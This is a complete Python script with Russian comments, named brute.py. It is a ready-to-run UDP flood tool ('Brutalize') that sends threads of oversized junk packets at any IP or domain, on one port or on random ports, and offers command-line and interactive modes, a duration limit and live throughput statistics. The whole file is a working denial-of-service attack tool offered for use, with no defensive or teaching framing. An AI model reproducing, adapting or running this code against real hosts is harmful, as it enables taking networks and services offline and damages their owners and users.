#!/usr/bin/env python3
"""
brute.py - UDP-флуд (Brutalize) с управлением из командной строки.

Примеры:
    python brute.py 1.2.3.4                        # все порты, дефолт force/threads
    python brute.py 1.2.3.4 80                     # только порт 80
    python brute.py 1.2.3.4 80 -f 1400 -t 250      # свои параметры
    python brute.py example.com --duration 30      # 30 секунд и выход
    python brute.py 1.2.3.4 53 -q                  # без статистики
    python brute.py                                # интерактивный режим
"""

import argparse
import ipaddress
import signal
import socket as socket_mod
import sys
import threading
import time
from getpass import getpass as hinput
from random import randint
from socket import AF_INET, SOCK_DGRAM, socket

try:
    from pystyle import Add, Center, Col, Colorate, Cursor, System
    _STYLE = True
except ImportError:
    _STYLE = False

    class Col:
        light_red = light_blue = white = blue = purple = ""

    class Center:
        @staticmethod
        def XCenter(s):
            return s

    class Add:
        @staticmethod
        def Add(a, b, center=False):
            return a + "\n" + b


# ---------------------------------------------------------------- оформление

ascii_art = r'''

▀█████████▄     ▄████████ ███    █▄      ███        ▄████████ 
  ███    ███   ███    ███ ███    ███ ▀█████████▄   ███    ███ 
  ███    ███   ███    ███ ███    ███    ▀███▀▀██   ███    █▀  
 ▄███▄▄▄██▀   ▄███▄▄▄▄██▀ ███    ███     ███   ▀  ▄███▄▄▄     
▀▀███▀▀▀██▄  ▀▀███▀▀▀▀▀   ███    ███     ███     ▀▀███▀▀▀     
  ███    ██▄ ▀███████████ ███    ███     ███       ███    █▄  
  ███    ███   ███    ███ ███    ███     ███       ███    ███ 
▄█████████▀    ███    ███ ████████▀     ▄████▀     ██████████ 
               ███    ███                                              '''

banner_art = r"""
       █████████████████████
    ████▀                 ▀████
  ███▀                       ▀███
 ██▀                           ▀██
█▀                               ▀█
█                                 █
█   █████                 █████   █
█  ██▓▓▓███             ███▓▓▓██  █
█  ██▓▓▓▓▓██           ██▓▓▓▓▓██  █
█  ██▓▓▓▓▓▓██         ██▓▓▓▓▓▓██  █
█▄  ████▓▓▓▓██       ██▓▓▓▓████  ▄█
▀█▄   ▀███▓▓▓██     ██▓▓▓███▀   ▄█▀
  █▄    ▀█████▀     ▀█████▀    ▄█
  ██           ▄█ █▄           ██
  ██           ██ ██           ██
  ██                           ██
  ▀██  ██▀██  █  █  █  ██▀██  ██▀
   ▀████▀ ██  █  █  █  ██ ▀████▀
          ██  █  █  █  ██  
          ██  █  █  █  ██
          ██  █  █  █  ██
           █▄▄█▄▄█▄▄█▄▄█""".replace('▓', '▀')

banner = Add.Add(ascii_art, banner_art, center=True)

fluo = Col.light_red
fluo2 = Col.light_blue
white = Col.white

if _STYLE:
    blue = Col.StaticMIX((Col.blue, Col.black))
    bpurple = Col.StaticMIX((Col.purple, Col.black, blue))
    purple = Col.StaticMIX((Col.purple, blue, Col.white))
else:
    blue = bpurple = purple = ""


def init():
    if _STYLE and sys.stdout.isatty():
        System.Size(140, 40)
        System.Title(".B.r.u.t.e. .-. .b.y. .b.i.l.l.y.t.h.e.g.o.a.t.3.5.6.".replace('.', ''))
        Cursor.HideCursor()


def stage(text, symbol='...'):
    if not _STYLE:
        return f"[{symbol}] {text}"
    col1 = purple
    col2 = white
    return f" {Col.Symbol(symbol, col2, col1, '{', '}')} {col2}{text}"


def error(text, start='\n'):
    hinput(f"{start} {Col.Symbol('!', fluo, white) if _STYLE else '[!]'} {fluo}{text}")
    sys.exit(1)


# ---------------------------------------------------------------- ядро


class Brutalize:

    def __init__(self, ip, port, force, threads):
        self.ip = ip
        self.port = port
        self.force = force
        self.threads = threads

        self.client = socket(family=AF_INET, type=SOCK_DGRAM)
        self.data = str.encode("x" * self.force)
        self.len = len(self.data)

        self.on = False
        self.lock = threading.Lock()
        self.workers = []
        self.sent = 0          # байт с последнего тика
        self.packets = 0
        self.total = 0         # всего байт
        self.errors = 0
        self.mbps = 0.0
        self.started = 0.0

    def flood(self):
        self.on = True
        self.started = time.time()
        for _ in range(self.threads):
            t = threading.Thread(target=self.send, daemon=True)
            t.start()
            self.workers.append(t)
        threading.Thread(target=self.info, daemon=True).start()

    def stop(self):
        self.on = False
        for t in self.workers:
            t.join(timeout=1.0)

    def info(self):
        interval = 0.1
        while self.on:
            time.sleep(interval)
            with self.lock:
                sent, pkts = self.sent, self.packets
                self.sent = 0
                self.packets = 0
            self.total += sent
            self.mbps = sent * 8 / interval / 1_000_000
            print(
                stage(
                    f"{fluo}{self.mbps:8.1f} Mb/s {white}| {fluo2}{pkts:>7} pkt/s "
                    f"{white}| Total: {fluo}{self.total / 1_000_000_000:.2f} Gb"
                    f"{white}   "
                ),
                end='\r',
                flush=True,
            )

    def send(self):
        while self.on:
            try:
                self.client.sendto(self.data, self._randaddr())
                with self.lock:
                    self.sent += self.len
                    self.packets += 1
            except OSError:
                with self.lock:
                    self.errors += 1

    def _randaddr(self):
        return (self.ip, self.port or randint(1, 65535))


# ---------------------------------------------------------------- ввод


def resolve(target):
    """Принимает IPv4 или доменное имя, возвращает IPv4."""
    try:
        ipaddress.IPv4Address(target)
        return target
    except ipaddress.AddressValueError:
        pass
    try:
        return socket_mod.gethostbyname(target)
    except OSError:
        error(f"Не удалось разрезолвить хост: {target}")


def parse_port(value):
    if value in (None, '', 'all', '*'):
        return None
    try:
        port = int(value)
    except ValueError:
        error("Порт должен быть числом.")
    if not 1 <= port <= 65535:
        error("Порт должен быть в диапазоне 1-65535.")
    return port


def parse_positive(value, name, maximum=None):
    try:
        num = int(value)
    except ValueError:
        error(f"{name} должен быть целым числом.")
    if num < 1 or (maximum and num > maximum):
        error(f"{name} вне допустимого диапазона.")
    return num


def interactive():
    print()
    if _STYLE:
        print(Colorate.Diagonal(Col.DynamicMIX((Col.white, bpurple)), Center.XCenter(banner)))
    else:
        print(banner)

    ip = input(stage(f"Enter the IP to Brutalize {purple}->{fluo2} ", '?'))
    print()
    ip = resolve(ip)

    port = parse_port(input(stage(
        f"Enter port {purple}[{white}press {fluo2}enter{white} to attack all ports{purple}] {purple}->{fluo2} ", '?')))
    print()

    force = parse_positive(
        input(stage(f"Bytes per packet {purple}[{white}press {fluo2}enter{white} for 1250{purple}] {purple}->{fluo2} ", '?'))
        or 1250, "Bytes per packet", 65507)
    print()

    threads = parse_positive(
        input(stage(f"Threads {purple}[{white}press {fluo2}enter{white} for 100{purple}] {purple}->{fluo2} ", '?'))
        or 100, "Threads")
    print()

    return ip, port, force, threads, None, False, False


# ---------------------------------------------------------------- main


def main(argv=None):
    parser = argparse.ArgumentParser(
        prog="brute.py",
        description="UDP-флуд. Без аргументов запускается интерактивный режим.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "примеры:\n"
            "  python brute.py 1.2.3.4\n"
            "  python brute.py 1.2.3.4 80 -f 1400 -t 250\n"
            "  python brute.py example.com --duration 30 -q\n"
        ),
    )
    parser.add_argument("target", nargs="?", help="IP или домен")
    parser.add_argument("port", nargs="?", help="порт (по умолчанию все)")
    parser.add_argument("-f", "--force", default="1250", help="байт на пакет (по умолчанию 1250)")
    parser.add_argument("-t", "--threads", default="100", help="потоков (по умолчанию 100)")
    parser.add_argument("-d", "--duration", type=float, default=None, help="длительность в секундах")
    parser.add_argument("-q", "--quiet", action="store_true", help="не печатать статистику")
    parser.add_argument("--no-banner", action="store_true", help="без ASCII-баннера")
    args = parser.parse_args(argv)

    init()

    if args.target is None:
        ip, port, force, threads, duration, quiet, no_banner = interactive()
    else:
        ip = resolve(args.target)
        port = parse_port(args.port)
        force = parse_positive(args.force, "Bytes per packet", 65507)
        threads = parse_positive(args.threads, "Threads")
        duration = args.duration
        quiet = args.quiet
        no_banner = args.no_banner

    if not no_banner and not quiet:
        print()
        if _STYLE:
            print(Colorate.Diagonal(Col.DynamicMIX((Col.white, bpurple)), Center.XCenter(banner)))
        else:
            print(banner)

    cport = '' if port is None else f'{purple}:{fluo2}{port}'
    print(stage(f"Starting attack on {fluo2}{ip}{cport}{white}: "
                f"{force} B/pkt, {threads} threads."))

    brute = Brutalize(ip, port, force, threads)

    stop_event = threading.Event()

    def handle(signum, frame):
        stop_event.set()

    signal.signal(signal.SIGINT, handle)
    try:
        signal.signal(signal.SIGTERM, handle)
    except (AttributeError, ValueError):
        pass

    try:
        brute.flood()
    except Exception as exc:
        brute.stop()
        error(f"Фатальная ошибка, атака остановлена: {exc}", '')

    if duration:
        stop_event.wait(duration)
    else:
        while not stop_event.wait(0.5):
            pass

    brute.stop()
    elapsed = max(time.time() - brute.started, 0.001)

    print()
    print(stage(
        f"Stopped. {fluo2}{ip}{cport}{white} -> {fluo}{brute.total / 1_000_000_000:.2f} Gb"
        f"{white} за {elapsed:.1f}s "
        f"(avg {brute.total * 8 / elapsed / 1_000_000:.1f} Mb/s, ошибок: {brute.errors}).", '.'))

    if not args.target:
        print()
        hinput(stage(f"Press {fluo2}enter{white} to {fluo}exit{white}.", '.'))


if __name__ == '__main__':
    main()